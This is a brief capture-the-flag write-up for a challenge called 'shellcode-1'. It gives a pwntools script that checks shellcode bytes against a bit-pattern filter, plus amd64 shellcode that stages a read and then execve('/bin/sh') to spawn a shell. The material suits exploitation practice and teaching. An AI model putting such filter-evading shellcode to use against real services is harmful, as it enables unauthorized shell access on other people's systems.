# shellcode-1

This challenge took me much longer than I'm willing to admit.  The hardest part was really just finding which instructions were available for use.  I wrote the following script to check shellcode for bad bytes.

```py
from pwn import *

context.update(arch='amd64', os='linux')

def check(instruction):
    bs = asm(instruction)

    for i in range(len(bs)):
        if bs[i] == 5:
            continue
        elif bs[i] & 2 == 0:
            print('bad')
            return
    print('good')
```

Essentially, you can only use bytes that have the 2 bit set, if the value of the byte is 5, or if the instruction is a syscall.  After much struggle, I finally came up with the following shellcode:

```as
xchg eax, edi
push rdx
push rdi
push rdi
push rdi

push rdx
pop rsi

xchg eax, edi
pop rdi

syscall

pop rsi
pop rdx
push 2
pop rdi
add edi, 55
add edi, 2
xchg eax, edi
pop rdi
syscall
```

After the `read` call, I sent `/bin/sh\00`, ending everything with `execve("/bin/sh", 0, 0)`.
